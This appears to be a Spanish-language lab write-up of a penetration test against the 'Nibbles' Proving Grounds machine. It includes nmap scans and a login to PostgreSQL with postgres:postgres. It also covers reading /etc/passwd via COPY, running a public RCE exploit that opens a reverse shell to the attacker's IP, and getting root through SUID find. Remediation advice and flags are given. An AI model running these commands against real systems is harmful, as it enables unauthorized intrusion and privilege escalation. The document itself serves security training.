# Informe de Test de Intrusión — Nibbles (Proving Grounds)

Metodología: Enumeración de Infraestructura → Metodología Web

---

## 1.0 Informe de test de intrusión

### 1.1 Introducción

Este informe recoge todos los pasos necesarios para comprometer con éxito la máquina **Nibbles** de Proving Grounds (Offensive Security). Se incluye, junto a cada paso, la información de apoyo utilizada (capturas, comandos y pruebas). El documento está redactado desde el punto de vista de la **corrección y la reproducibilidad**: siguiendo estos pasos debe ser posible volver a comprometer la máquina.

### 1.2 Objetivo

El objetivo de esta evaluación es realizar un test de intrusión contra el sistema objetivo, obteniendo acceso siguiendo un enfoque metódico, desde el reconocimiento inicial hasta la obtención de las flags de usuario (`local.txt`) y de sistema (`proof.txt`).

### 1.3 Requisitos

Se requiere completar el informe incluyendo las siguientes secciones:

- Resumen general de alto nivel y recomendaciones (no técnico).
- Descripción de la metodología y de los pasos realizados.
- Cada hallazgo acompañado de capturas, comandos, código de ejemplo y el fichero de prueba (`proof` / flags).

---

## 2.0 Informe — Resumen de alto nivel

Se encargó la realización de un test de intrusión contra la máquina **Nibbles (192.168.198.47)**. El objetivo era evaluar el sistema, identificar los servicios expuestos y explotar sus fallos, reportando los hallazgos.

- **Nibbles** — La web del puerto 80 daba una pista indicando que usuario y contraseña debían ser el mismo valor. Aplicada al servicio **PostgreSQL**, esa pista reveló las credenciales `postgres:postgres`. Desde la base de datos se leyó `/etc/passwd` (identificando al usuario `wilson`) y, aprovechando una **RCE conocida de PostgreSQL** (carga de una librería compartida maliciosa), se obtuvo una shell como el usuario `postgres`, con la que se accedió al directorio personal de `wilson` y se obtuvo la flag de usuario. El binario `/usr/bin/find`, con **bit SUID**, permitió escalar directamente a **root**.

### 2.1 Informe — Recomendaciones

- **No usar credenciales por defecto ni previsibles** (usuario y contraseña iguales) en servicios de base de datos expuestos.
- **Restringir el acceso a PostgreSQL** a las IPs que realmente lo necesiten (firewall / `pg_hba.conf`) y no exponerlo a la red en general.
- **Actualizar PostgreSQL** y revisar los permisos de `superuser`, que permiten cargar funciones y librerías arbitrarias (`lo_import`/`CREATE FUNCTION ... AS 'lib.so'`) derivando en ejecución remota de código.
- **Revisar los binarios con bit SUID**: `/usr/bin/find` nunca debe tener SUID, ya que permite ejecutar comandos arbitrarios con los privilegios de su propietario (root). Ver GTFOBins.

---

## 3.0 Informe — Metodologías

### 3.1 Informe — Recopilación de información

La dirección IP concreta del objetivo fue:

**Red del laboratorio**
```
192.168.198.47
```

IP de la máquina atacante (túnel VPN): `192.168.45.189`

### 3.2 Informe — Enumeración de servicios

Escaneo completo de puertos con Nmap:

```bash
nmap -p- --open -T4 192.168.198.47
```

![](<imagenes/nibbles_01_nmap_full.png>)

Escaneo de versiones y scripts sobre los puertos abiertos:

```bash
nmap -p 21,22,80,5437 -sCV 192.168.198.47
```

![](<imagenes/nibbles_02_nmap_sv.png>)

| Dirección IP del servidor | Puertos abiertos | Servicio / Banner |
|---------------------------|------------------|-------------------|
| 192.168.198.47 | TCP: 21 | FTP — vsftpd 3.0.3 |
| 192.168.198.47 | TCP: 22 | SSH — OpenSSH 8.2p1 |
| 192.168.198.47 | TCP: 80 | HTTP — Apache 2.4.41 (Nibbles Store) |
| 192.168.198.47 | TCP: 5437 | PostgreSQL |

El FTP no admite acceso anónimo, por lo que se descarta esta vía:

![](<imagenes/nibbles_04_ftp_check.png>)

### 3.3 Informe — Explotación (Penetration)

**Vulnerabilidad explotada:** Credenciales débiles en PostgreSQL + ejecución remota de código vía librería compartida maliciosa
**Sistema vulnerable:** 192.168.198.47 (puerto 5437, servicio PostgreSQL)
**Explicación de la vulnerabilidad:** el servicio PostgreSQL acepta las credenciales `postgres:postgres` (usuario y contraseña iguales, según la pista de la web). Al tratarse de una cuenta con privilegios de `superuser`, es posible usar funciones de PostgreSQL para escribir una librería compartida maliciosa en disco y registrarla como función SQL, lo que permite ejecutar comandos del sistema operativo directamente desde una consulta.
**Corrección de la vulnerabilidad:** establecer credenciales robustas, restringir el acceso de red al servicio y limitar los privilegios de las cuentas que no necesiten ser `superuser`.
**Severidad:** Crítica

**Recopilación de información:**

La web del puerto 80 es una tienda de aperitivos que da una pista: para el acceso de empleados, el usuario y la contraseña deben ser **el mismo valor**:

![](<imagenes/nibbles_03_web_hint.png>)

Aplicando esa pista al servicio PostgreSQL del puerto 5437 se prueba `postgres:postgres`, credenciales que resultan válidas:

```bash
psql -h 192.168.198.47 -U postgres
```

![](<imagenes/nibbles_05_psql_login.png>)

Dentro de PostgreSQL se usa `COPY ... FROM` para leer ficheros del sistema de ficheros del servidor. Se lee `/etc/passwd`, identificando a los usuarios `postgres` y `wilson`:

```sql
CREATE TABLE demo(t text);
COPY demo FROM '/etc/passwd';
SELECT * FROM demo;
```

![](<imagenes/nibbles_06_copy_passwd.png>)

Tras investigar vías de ejecución de código, se emplea el exploit público **[PostgreSQL_RCE](https://github.com/squid22/PostgreSQL_RCE)**, que sube una librería compartida maliciosa a través de `lo_import`/`CREATE FUNCTION` y la registra como función SQL para obtener ejecución de comandos:

```bash
git clone https://github.com/squid22/PostgreSQL_RCE
python3 PostgreSQL_RCE.py -t 192.168.198.47 -p 5437 -U postgres -P postgres -i 192.168.45.189 -l 4444
```

![](<imagenes/nibbles_07_postgresql_rce.png>)

Con un *listener* a la escucha, se recibe la conexión y se obtiene una shell como **`postgres`**:

```bash
nc -lvnp 4444
```

![](<imagenes/nibbles_08_revshell_postgres.png>)

Desde esta cuenta se accede al directorio personal de **`wilson`**, donde se encuentra la **flag de usuario** (`local.txt`):

```bash
cat /home/wilson/local.txt
```

![](<imagenes/nibbles_09_wilson_userflag.png>)

**Prueba (flag de usuario):**

```
local.txt → e9a62bcf4ed5a7ac6e55c98db9ef0e9a
```

**Escalada de privilegios**

**Vulnerabilidad explotada:** binario `/usr/bin/find` con bit SUID
**Sistema vulnerable:** 192.168.198.47 (usuario `postgres` → root)
**Explicación de la vulnerabilidad:** `find` tiene activado el bit SUID, por lo que se ejecuta con los privilegios de su propietario (root). Su parámetro `-exec` permite invocar cualquier comando, incluido un intérprete de comandos, heredando esos privilegios (técnica documentada en GTFOBins).
**Corrección de la vulnerabilidad:** retirar el bit SUID de `/usr/bin/find` y auditar periódicamente los binarios SUID del sistema.
**Severidad:** Crítica

Se buscan binarios con bit SUID. Destaca `/usr/bin/find`, que no debería tenerlo:

```bash
find / -perm -4000 -type f 2>/dev/null
```

![](<imagenes/nibbles_10_suid_find.png>)

Siguiendo la técnica documentada en **GTFOBins** para `find`, se invoca una shell a través de `-exec`, obteniendo una shell como **root** y la **flag de sistema** (`proof.txt`):

```bash
/usr/bin/find . -exec /bin/sh -p \; -quit
```

![](<imagenes/nibbles_11_find_root_flag.png>)

**Prueba (flag de sistema):**

```
proof.txt → c29f751202643e1ebf688bb05e921e41
```

### 3.4 Informe — Limpieza (House Cleaning)

Tras completar los objetivos, se eliminó de la máquina la librería compartida maliciosa cargada en PostgreSQL y la función SQL registrada para la RCE, dejando el sistema en su estado original.
